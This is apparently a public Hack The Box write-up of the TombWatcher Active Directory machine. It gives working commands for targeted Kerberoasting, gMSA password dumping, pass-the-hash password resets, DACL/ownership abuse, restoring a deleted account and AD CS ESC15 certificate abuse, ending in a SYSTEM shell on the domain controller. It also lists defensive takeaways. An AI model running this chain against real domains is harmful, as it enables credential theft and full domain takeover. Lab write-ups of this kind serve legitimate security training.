---
title: "HTB - TombWatcher Writeup"
date: 2026-11-24 00:00:00 -0500
categories: [Hack The Box, Active Directory]
tags: [active-directory, bloodhound, targeted-kerberoasting, acl-abuse, gmsa, pass-the-hash, adcs, esc15, certificate-services, deleted-objects, winrm, impacket]
image:
  path: /assets/img/tombwatcher.png
permalink: /posts/tombwatcher/
---

## Overview

TombWatcher is an Active Directory machine that starts with supplied credentials for `henry`. The initial foothold comes from abusing a **WriteSPN** relationship to perform targeted Kerberoasting against Alfred. After cracking Alfred's password, group membership can be modified to gain access to a Group Managed Service Account (gMSA) password.

The gMSA's NT hash is then used to change Sam's password. From Sam, ownership and DACL control over John provide another credential transition, leading to a WinRM shell on the domain controller.

The final escalation involves restoring a deleted `cert_admin` account and abusing an AD CS **ESC15** misconfiguration to obtain an Administrator certificate and ultimately execute commands as `NT AUTHORITY\\SYSTEM`.

## Initial Enumeration

The target is a Windows domain controller:

| Item | Value |
|---|---|
| Hostname | `DC01` |
| Domain | `tombwatcher.htb` |
| Starting user | `henry` |
| Starting password | `<REDACTED>` |
| Target | `<TARGET_IP>` |

The scan identified the usual Active Directory services, including DNS (53), Kerberos (88), LDAP (389/636), SMB (445), RPC, and WinRM (5985).

The supplied credentials were valid over SMB. The accessible shares were limited to the standard `IPC$`, `NETLOGON`, and `SYSVOL` shares; no useful files were found in the domain shares.

I also enumerated domain users with Impacket's `lookupsid.py` and checked for Kerberoastable accounts and AS-REP roastable users. The ordinary Kerberoasting query returned no entries, and the listed accounts did not have Kerberos pre-authentication disabled.

BloodHound collection revealed the first useful relationship:

```text
henry -- WriteSPN --> alfred
```

## Targeted Kerberoasting: Henry to Alfred

Although Alfred did not have a registered SPN, Henry's `WriteSPN` permission made it possible to temporarily set one and request a service ticket.

Run targeted Kerberoasting with the starting account:

```bash
targetedKerberoast.py \
  -d 'tombwatcher.htb' \
  -u 'henry' \
  -p '<HENRY_PASSWORD>'
```

The tool successfully added an SPN to Alfred, requested the TGS, printed the Kerberos hash, and removed the temporary SPN.

Save the resulting hash and crack it with John:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt alfred.hash
```

The recovered credential was:

```text
alfred : <REDACTED>
```

This provides the next domain account.

## Add Alfred to the Infrastructure Group

BloodHound showed that Alfred could add himself to the `INFRASTRUCTURE` group:

```text
alfred -- AddSelf --> INFRASTRUCTURE
```

Use `bloodyAD` to add Alfred:

```bash
bloodyAD \
  --host '<DC_IP>' \
  -d 'tombwatcher.htb' \
  -u 'alfred' \
  -p '<ALFRED_PASSWORD>' \
  add groupMember 'INFRASTRUCTURE' 'alfred'
```

Verify the membership:

```bash
net rpc group members "INFRASTRUCTURE" \
  -U "tombwatcher.htb"/"alfred"%"<ALFRED_PASSWORD>" \
  -S '<DC_HOST>'
```

Alfred should now appear as a member of `INFRASTRUCTURE`.

## Read the gMSA Password

The next BloodHound relationship is:

```text
INFRASTRUCTURE
  -- ReadGMSAPassword --> ansible_dev$
```

Use `gMSADumper.py` to retrieve the managed password material:

```bash
python3 gMSADumper.py \
  -u 'alfred' \
  -p '<ALFRED_PASSWORD>' \
  -d 'tombwatcher.htb'
```

The output includes the NT hash and Kerberos AES keys for `ansible_dev$`. The NT hash can be used for pass-the-hash authentication.

## Pass-the-Hash: ansible_dev$ to Sam

The attack path indicates that `ansible_dev$` can force a password change for Sam:

```text
ansible_dev$ -- ForceChangePassword --> sam
```

Use the gMSA NT hash to change Sam's password over RPC:

```bash
pth-net rpc password "sam" '<NEW_SAM_PASSWORD>' \
  -U "tombwatcher.htb"/"ansible_dev$"%"<LM_HASH>:<ANSIBLE_DEV_NT_HASH>" \
  -S '<DC_HOST>'
```

Then validate the new credential:

```bash
nxc smb <DC_IP> -u 'sam' -p '<NEW_SAM_PASSWORD>'
```

A successful authentication confirms that Sam's password was changed.

## Abuse Ownership and DACL Rights: Sam to John

BloodHound showed that Sam could take ownership of John, then grant himself full control:

```text
sam -- WriteOwner --> john
```

First, inspect John's current owner:

```bash
owneredit.py -action read \
  -target 'john' \
  'tombwatcher.htb'/'sam':'<SAM_PASSWORD>'
```

Change the owner to Sam:

```bash
owneredit.py -action write \
  -new-owner 'sam' \
  -target 'john' \
  'tombwatcher.htb'/'sam':'<SAM_PASSWORD>'
```

After taking ownership, grant Sam `FullControl` over John's object:

```bash
dacledit.py -action write \
  -rights 'FullControl' \
  -principal 'sam' \
  -target 'john' \
  'tombwatcher.htb'/'sam':'<SAM_PASSWORD>'
```

With control over John's account, change his password:

```bash
net rpc password 'john' '<NEW_JOHN_PASSWORD>' \
  -U 'tombwatcher.htb'/'sam'%'<SAM_PASSWORD>' \
  -S '<DC_HOST>'
```

Validate the new credential and check WinRM access:

```bash
nxc smb <DC_IP> -u 'john' -p '<NEW_JOHN_PASSWORD>'
nxc winrm <DC_IP> -u 'john' -p '<NEW_JOHN_PASSWORD>'
```

The WinRM check reports that John has remote management access. Connect:

```bash
evil-winrm -i <DC_IP> -u john -p '<NEW_JOHN_PASSWORD>'
```

Confirm the session:

```powershell
whoami
hostname
```

The shell runs as `tombwatcher\\john` on `DC01`.

## User Flag

John's desktop contains `user.txt`:

```powershell
type C:\\Users\\john\\Desktop\\user.txt
```

The flag value is omitted from this public writeup.

## Restore the Deleted cert_admin Account

The privilege-escalation path initially suggested an AD CS relationship involving John. The first attempt to create a custom certificate template did not provide a working escalation. Rather than continuing down that route, inspect deleted Active Directory objects.

From the John WinRM session, query deleted objects:

```powershell
Get-ADObject -ldapFilter:"(msDS-LastKnownRDN=*)" -IncludeDeletedObjects
```

The results contain deleted user objects named `cert_admin`. There are multiple deleted-object records, so identify the relevant object and its GUID before restoring it.

Restore the selected object:

```powershell
Restore-ADObject -Identity '<DELETED_OBJECT_GUID>'
```

Then enable the account:

```powershell
Enable-ADAccount -Identity cert_admin
```

Verify that `cert_admin` is present:

```powershell
net user
```

John's `GenericAll` relationship to `cert_admin` can now be used to set a password:

```text
john -- GenericAll --> cert_admin
```

For example, change the password with `net rpc`:

```bash
net rpc password "cert_admin" '<NEW_CERT_ADMIN_PASSWORD>' \
  -U "tombwatcher.htb"/"john"%"<JOHN_PASSWORD>" \
  -S '<DC_IP>'
```

## AD CS Enumeration: ESC15

With a working `cert_admin` credential, enumerate certificate templates:

```bash
certipy find \
  -vulnerable \
  -stdout \
  -u 'cert_admin@tombwatcher.htb' \
  -p '<CERT_ADMIN_PASSWORD>' \
  -dc-ip '<DC_IP>'
```

The output identifies the `WebServer` template and reports **ESC15**:

- The template allows the enrollee to supply the subject.
- The template uses schema version 1.
- The template is enabled on the `tombwatcher-CA-1` certificate authority.
- The template is configured for Server Authentication.

ESC15 (CVE-2024-49019) concerns application-policy handling in vulnerable AD CS environments. In this scenario, the enrollee can request a certificate with a specified application policy, allowing the WebServer template to be used in a certificate-agent workflow.

Request a certificate with the `Certificate Request Agent` application policy:

```bash
certipy req \
  -u 'cert_admin@tombwatcher.htb' \
  -p '<CERT_ADMIN_PASSWORD>' \
  -dc-ip '<DC_IP>' \
  -target 'DC01.tombwatcher.htb' \
  -ca 'tombwatcher-CA-1' \
  -template 'WebServer' \
  -application-policies 'Certificate Request Agent'
```

The request returns a certificate and private key, saved as a PFX file. Keep the PFX private; it is credential material.

## Request a Certificate on Behalf of Administrator

Use the certificate-agent PFX to request a certificate on behalf of the domain Administrator, using the `User` template:

```bash
certipy req \
  -u 'cert_admin@tombwatcher.htb' \
  -p '<CERT_ADMIN_PASSWORD>' \
  -dc-ip '<DC_IP>' \
  -target 'DC01.tombwatcher.htb' \
  -ca 'tombwatcher-CA-1' \
  -template 'User' \
  -pfx 'cert_admin.pfx' \
  -on-behalf-of 'tombwatcher\\Administrator'
```

The resulting Administrator certificate and private key are saved to `administrator.pfx`.

## Authenticate as Administrator

Authenticate using the issued PFX:

```bash
certipy auth \
  -pfx 'administrator.pfx' \
  -dc-ip '<DC_IP>'
```

The first attempt returned a Kerberos clock-skew error. The target's clock was approximately three hours ahead of the scanner, so synchronize the local command environment with the domain controller's time and retry. The notes used `faketime` with the time returned by `ntpdate`:

```bash
faketime -f "$(ntpdate -q tombwatcher.htb | awk '{print $4}')" bash
```

Then run the authentication command again:

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '<DC_IP>'
```

Certipy successfully obtained a TGT and retrieved the Administrator NT hash. The hash is intentionally redacted.

You can also use the PFX to open Certipy's LDAP shell:

```bash
certipy auth \
  -pfx 'administrator.pfx' \
  -dc-ip '<DC_IP>' \
  -ldap-shell
```

The LDAP shell confirms the authenticated identity as `TOMBWATCHER\\Administrator`.

## Obtain a SYSTEM Shell

Use the retrieved Administrator NT hash with Impacket's `psexec.py`:

```bash
psexec.py \
  -hashes '<LM_HASH>:<ADMINISTRATOR_NT_HASH>' \
  'Administrator@tombwatcher.htb'
```

Verify the resulting shell:

```cmd
whoami
hostname
```

The result is:

```text
nt authority\\system
DC01
```

The machine is fully compromised.

## Root Flag

The root flag is located on the Administrator desktop:

```cmd
type C:\\Users\\Administrator\\Desktop\\root.txt
```

The flag value is omitted from this public writeup.

## Attack Path Summary

```text
henry
  |
  | WriteSPN
  v
targeted Kerberoasting
  |
  v
alfred
  |
  | AddSelf
  v
INFRASTRUCTURE
  |
  | ReadGMSAPassword
  v
ansible_dev$
  |
  | ForceChangePassword
  v
sam
  |
  | WriteOwner + DACL FullControl
  v
john
  |
  | WinRM
  v
DC01 user shell
  |
  | Restore deleted cert_admin
  | GenericAll / password reset
  v
cert_admin
  |
  | AD CS ESC15
  v
Certificate Request Agent PFX
  |
  | Request certificate on behalf of Administrator
  v
Administrator PFX
  |
  | Certificate authentication
  v
Administrator NT hash
  |
  | PsExec
  v
NT AUTHORITY\\SYSTEM
```

## Key Takeaways

- **WriteSPN can enable targeted Kerberoasting.** An account does not need an existing SPN if an attacker can temporarily write one.
- **Group membership can unlock gMSA secrets.** Review `ReadGMSAPassword` relationships and verify the effective group memberships that grant access.
- **A gMSA hash is useful credential material.** Where the account has delegated rights, its NT hash can support pass-the-hash authentication.
- **WriteOwner is not harmless.** Taking ownership of an AD object can allow an attacker to modify its DACL and obtain control over the account.
- **Deleted AD objects deserve attention.** Tombstoned accounts may retain useful group relationships or permissions if they can be restored.
- **AD CS template settings need careful review.** ESC15 can turn a seemingly limited certificate template into a path toward certificate-agent abuse in vulnerable environments.
- **Kerberos depends on time synchronization.** Significant clock skew can prevent otherwise valid certificate-based authentication from obtaining a TGT.

## References

- [BloodHound](https://github.com/SpecterOps/BloodHound)
- [bloodyAD](https://github.com/CravateRouge/bloodyAD)
- [Certipy](https://github.com/ly4k/Certipy)
- [gMSADumper](https://github.com/micahvandeusen/gMSADumper)
- [Impacket](https://github.com/fortra/impacket)
- [Targeted Kerberoast](https://github.com/ShutdownRepo/targetedKerberoast)
- [Restoring deleted Active Directory objects](https://www.lepide.com/how-to/restore-deleted-objects-in-active-directory.html)
- [TombWatcher reference notes](https://a45hw1n.github.io/posts/tombwatcher-htb/)
